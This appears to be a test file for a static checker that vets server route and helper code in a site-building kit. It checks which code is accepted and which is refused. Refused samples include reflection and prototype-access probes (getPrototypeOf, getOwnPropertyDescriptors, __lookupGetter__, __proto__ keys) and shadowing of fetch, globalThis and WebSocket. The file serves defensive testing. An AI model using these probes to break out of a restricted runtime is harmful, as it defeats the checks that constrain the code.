    expect(problemsOf(route("const items = [1, 2, 3];\nconst pairs: number[] = [];\nfor (let i = 0; i < items.length - 1; i++) pairs.push(items[i + 1]);\nreturn ok(pairs);"))).toEqual([])
    expect(problemsOf(route("const arr = [1, 2, 3];\nreturn ok(arr[arr.length - 1]);"))).toEqual([])
    expect(problemsOf(route("const arr = [1, 2, 3];\nlet total = 0;\nfor (let i = 2; i >= 0; --i) total += arr[i * 1];\nfor (let j = 0; j < 3; j += 2) total += arr[j % 3];\nreturn ok(total);"))).toEqual([])
  })

  it.each([
    ["the descriptor probe", "return ok(Object.values(Object.getOwnPropertyDescriptors(Object.getPrototypeOf(() => 0)))[0].value);", ".getPrototypeOf"],
    ["getOwnPropertyDescriptors", "return ok(Object.getOwnPropertyDescriptors(ok));", ".getOwnPropertyDescriptors"],
    ["a string-keyed reflection", 'return ok((Object as unknown as Record<string, unknown>)["getPrototypeOf"]);', ".getPrototypeOf"],
    ["a destructured reflection", "const { getOwnPropertyNames } = Object;\nreturn ok(getOwnPropertyNames(ok));", ".getOwnPropertyNames"],
    ["defineProperty", 'return ok(Reflect.defineProperty(ok, "a", {}));', ".defineProperty"],
    ["__lookupGetter__", 'return ok((ok as any).__lookupGetter__("name"));', ".__lookupGetter__"],
    ["prototype", "return ok(ok.prototype);", ".prototype"],
    ["setPrototypeOf", "return ok(Object.setPrototypeOf({}, null));", ".setPrototypeOf"],
  ])("refuses %s", (_name, body, needle) => {
    expect(problemsOf(route(body)).join("\n")).toContain(needle)
  })

  it.each([
    ["constructor", "return ok({ constructor: 1 });"],
    ["a string __proto__", 'return ok({ "__proto__": { a: 1 } });'],
    ["prototype", "return ok({ prototype: {} });"],
    ["a method named constructor", "return ok({ constructor() { return 1; } });"],
  ])("refuses an object-literal key: %s", (_name, body) => {
    expect(problemsOf(route(body)).join("\n")).toContain("It gives an object the key")
  })

  it("keeps a class's own constructor", () => {
    const helper = "export class SlotTaken extends Error {\n  constructor(slot: string) {\n    super(slot);\n  }\n}\n"
    expect(siteServerFileProblems("server/availability.ts", helper, ctx({ access: null }))).toEqual([])
  })

  it("finds memory in a factory called when the module loads", () => {
    expect(problemsOf(route("return ok(tick());", "function makeCounter() {\n  let n = 0;\n  return () => ++n;\n}\nconst tick = makeCounter();"))).toContain(MEMORY)
    expect(problemsOf(route("store.items.push(1);\nreturn ok(1);", "const makeStore = () => ({ items: [] as number[] });\nconst store = makeStore();"))).toContain(MEMORY)
    // A factory of plain values, and the usual module-level consts, are fine.
    expect(problemsOf(route("return ok(SIZE);", "function sizeOf(name: string) {\n  return name.length;\n}\nconst SIZE = sizeOf(\"contact\");"))).toEqual([])
    expect(siteServerFileProblems("app/api/contact/route.ts", VALID_PUBLIC_FORM, ctx())).toEqual([])
  })
})

// Fix round 3: the coverage check's false positives pass, and its missing refusals fail.
describe("fix round 3", () => {
  const problemsOf = (code: string, path = "app/api/checkout/route.ts", extra: Partial<SiteServerFileContext> = {}) =>
    siteServerFileProblems(path, code, ctx(extra))
  const route = (body: string, before = "", imports = HTTP) => routeWith(imports, body, before)
  const helper = (code: string) => problemsOf(code, "server/availability.ts", { access: null })
  const PRICES = 'const PRICES = { basic: "price_basic", pro: "price_pro" } as const;'
  const READ_PLAN = 'const plan = new URL(request.url).searchParams.get("plan") ?? "";'

  describe("passes legitimate code", () => {
    it("a location pair that isn't a header", () => {
      const code = route(
        'const rows = [{ name: "A", location: "Leith" }];\nconst csv = rows.map((row) => COLUMNS.map(([field]) => (field === "name" ? row.name : row.location)).join(",")).join("\\n");\nreturn new Response(csv, { headers: { "content-type": "text/csv" } });',
        'const COLUMNS = [["name", "Name"], ["location", "Location"]] as const;',
      )
      expect(problemsOf(code)).toEqual([])
    })

    it("a location search param on a URL", () => {
      const code = route(
        'const url = new URL("https://api.openai.com/v1/places");\nurl.searchParams.set("location", "Leith");\nconst params = new URLSearchParams();\nparams.append("location", "Leith");\nconst answer = await serverFetch(url);\nreturn ok(await answer.json());',
        "",
        'import { ok, route, serverFetch } from "@/server/http";',
      )
      expect(problemsOf(code)).toEqual([])
    })

    it("a factory of plain config", () => {
      const code = VALID_PUBLIC_FORM.replace(
        'const LIMIT = { bucket: "contact", limit: 5, windowSeconds: 600 };',
        'function limitFor(bucket: string) {\n  return { bucket, limit: 5, windowSeconds: 600 };\n}\nconst LIMIT = limitFor("contact");',
      )
      expect(code).not.toBe(VALID_PUBLIC_FORM)
      expect(problemsOf(code, "app/api/contact/route.ts")).toEqual([])
    })

    it("a read guarded by Object.hasOwn, in a conditional or an enclosing if", () => {
      expect(problemsOf(route(`${READ_PLAN}\nconst price = Object.hasOwn(PRICES, plan) ? PRICES[plan as keyof typeof PRICES] : null;\nreturn ok({ price });`, PRICES))).toEqual([])
      expect(problemsOf(route(`${READ_PLAN}\nif (Object.hasOwn(PRICES, plan)) {\n  return ok({ price: PRICES[plan as keyof typeof PRICES] });\n}\nreturn ok({ price: null });`, PRICES))).toEqual([])
      expect(problemsOf(route(`${READ_PLAN}\nreturn ok({ price: Object.hasOwn(PRICES, plan) && PRICES[plan as keyof typeof PRICES] });`, PRICES))).toEqual([])
    })

    it("a kit name reused for a plain value in a helper", () => {
      expect(helper('export const route = "Route 66";\nexport function stopsOn(name: string): string[] {\n  return name === route ? ["Kingman"] : [];\n}\n')).toEqual([])
      expect(helper("export class Basket {\n  constructor(private items: string[]) {}\n  get size(): number {\n    return this.items.length;\n  }\n}\n")).toEqual([])
    })
  })

  describe("still refuses", () => {
    it("a location pair and a location set in header positions", () => {
      const checkoutWith = (code: string) => problemsOf(checkout(code)).join("\n")
      expect(checkoutWith('const pairs = [["Location", session.url!]]; return new Response(null, { status: 200, headers: pairs })')).toContain("ok({ url })")
      expect(checkoutWith('return new Response(null, { status: 200, headers: Object.fromEntries([["location", session.url!]]) })')).toContain("ok({ url })")
      expect(checkoutWith('const answer = ok({}); answer.headers.set("Location", session.url!); return answer')).toContain("ok({ url })")
    })

    it("a factory that keeps a closure, a method or captured state", () => {
      expect(problemsOf(route("return ok(counter.next());", "function makeCounter() {\n  let n = 0;\n  return { next: () => ++n };\n}\nconst counter = makeCounter();"))).toContain(MEMORY)
      expect(problemsOf(route("return ok(store.items.length);", "function makeStore() {\n  const items: string[] = [];\n  return { items };\n}\nconst store = makeStore();"))).toContain(MEMORY)
      expect(problemsOf(route("return ok(cache.size);", "const makeCache = () => {\n  const cache = new Map<string, number>();\n  return cache;\n};\nconst cache = makeCache();"))).toContain(MEMORY)
      expect(problemsOf(route("return ok(tools.add(1));", "function makeTools() {\n  return { add(n: number) { return n + 1; } };\n}\nconst tools = makeTools();"))).toContain(MEMORY)
    })

    it("an unguarded read, a guarded read that's called, a guarded write, and a key that changes", () => {
      expect(problemsOf(route(`${READ_PLAN}\nreturn ok({ price: PRICES[plan as keyof typeof PRICES] });`, PRICES))).toContain(COMPUTED_MESSAGE)
      const handlers = 'const HANDLERS = { ping: () => "pong" } as const;'
      expect(problemsOf(route(`${READ_PLAN}\nreturn ok(Object.hasOwn(HANDLERS, plan) ? HANDLERS[plan as keyof typeof HANDLERS]() : null);`, handlers))).toContain(COMPUTED_MESSAGE)
      expect(problemsOf(route(`${READ_PLAN}\nreturn ok(Object.hasOwn(HANDLERS, plan) ? HANDLERS[plan as keyof typeof HANDLERS].call(null) : null);`, handlers))).toContain(COMPUTED_MESSAGE)
      const write = problemsOf(route('const counts: Record<string, number> = { a: 0 };\nconst k = "a";\nif (Object.hasOwn(counts, k)) counts[k] = 1;\nreturn ok(counts);'))
      expect(write.join("\n")).toContain("counts.set(k, (counts.get(k) ?? 0) + 1)")
      expect(problemsOf(route(`let plan = "basic";\nplan = new URL(request.url).pathname;\nreturn ok(Object.hasOwn(PRICES, plan) ? PRICES[plan as keyof typeof PRICES] : null);`, PRICES))).toContain(COMPUTED_MESSAGE)
      // The guard has to name the same object and key.
      expect(problemsOf(route(`${READ_PLAN}\nconst other = { a: 1 };\nreturn ok(Object.hasOwn(other, plan) ? PRICES[plan as keyof typeof PRICES] : null);`, PRICES))).toContain(COMPUTED_MESSAGE)
    })

    it("a kit name that could stand in for the kit, in a helper", () => {
      expect(helper('import { serverFetch } from "@/server/http";\nexport const route = serverFetch;\n').join("\n")).toContain("only ever comes from")
      expect(helper("export function route(name: string): string {\n  return name;\n}\n").join("\n")).toContain("only ever comes from")
      expect(helper("export const stops = (serverFetch: string) => [serverFetch];\n").join("\n")).toContain("only ever comes from")
    })

    it.each([
      ["a catch parameter named fetch", "try {\n  JSON.parse(\"x\");\n} catch (fetch) {\n  return ok(String(fetch));\n}\nreturn ok(1);", "Don't reuse the name `fetch`."],
      ["a catch parameter named globalThis", "try {\n  JSON.parse(\"x\");\n} catch (globalThis) {\n  return ok(1);\n}\nreturn ok(1);", "Don't reuse the name `globalThis`."],
      ["a parameter named self", "const pick = (self: { a: number }) => self.a;\nreturn ok(pick({ a: 1 }));", "Don't reuse the name `self`."],
      ["a function named fetch", "function fetch(url: string) {\n  return url;\n}\nreturn ok(fetch(\"a\"));", "Don't reuse the name `fetch`."],
      ["a class named WebSocket", "class WebSocket {}\nreturn ok(new WebSocket());", "Don't reuse the name `WebSocket`."],
      ["an object-literal getter", "return ok({ get total() { return 1; } });", "getter or setter"],
      ["an object-literal setter", "const box = { set value(v: number) { void v; } };\nreturn ok(box);", "getter or setter"],
      ["String.raw", "return ok(String.raw`a${1}`);", "tagged template"],
      ["a local tag", "const tag = (parts: TemplateStringsArray) => parts.join(\"\");\nreturn ok(tag`a`);", "tagged template"],
      ["this at module level", "return ok(moduleThis);", "`this` outside a function or class", "const moduleThis = this;"],
      ["this in a module-level arrow", "return ok(selfOf());", "`this` outside a function or class", "const selfOf = () => this;"],
      ["a decorator", "return ok(1);", "decorator", "function sealed(target: unknown) { return target; }\n@sealed\nclass Box {}"],
    ])("%s", (_name, body, needle, before = "") => {
      expect(problemsOf(route(body, before)).join("\n")).toContain(needle)
    })

    it("keeps `this` in a class method and a function", () => {
      expect(helper("export class Counter {\n  total = 0;\n  add(n: number): number {\n    return this.total + n;\n  }\n}\nexport function self_(this: unknown) {\n  return this;\n}\n")).toEqual([])
    })
  })
})

describe("pureHelpersWithoutTests", () => {
  it("lists the pure helpers without a test", () => {
    expect(pureHelpersWithoutTests([{ path: "server/availability.ts", code: PURE }])).toEqual(["server/availability.ts"])
    expect(pureHelpersWithoutTests([{ path: "server/availability.ts", code: PURE }, { path: "server/availability.test.ts", code: VALID_TEST }])).toEqual([])
    expect(pureHelpersWithoutTests([{ path: "server/google.ts", code: USES_SERVER_FETCH }])).toEqual([])
  })

  it("leaves out helpers that reach data, sign-in or Stripe, and files that export no function", () => {
    expect(pureHelpersWithoutTests([{ path: "server/store.ts", code: `import { data } from "@/server/data";\n${PURE}` }])).toEqual([])
    expect(pureHelpersWithoutTests([{ path: "server/who.ts", code: `import { requireCaller } from "@/server/auth";\n${PURE}` }])).toEqual([])
    expect(pureHelpersWithoutTests([{ path: "server/pay.ts", code: `import Stripe from "stripe";\n${PURE}` }])).toEqual([])
    expect(pureHelpersWithoutTests([{ path: "server/prices.ts", code: "export const PRICES = [1, 2];\n" }])).toEqual([])
    expect(pureHelpersWithoutTests([{ path: "server/slots.ts", code: "export const slotsOf = (day: string) => [day];\n" }])).toEqual(["server/slots.ts"])
    expect(pureHelpersWithoutTests([{ path: "app/api/chat/route.ts", code: VALID_ROUTE }])).toEqual([])
  })
})
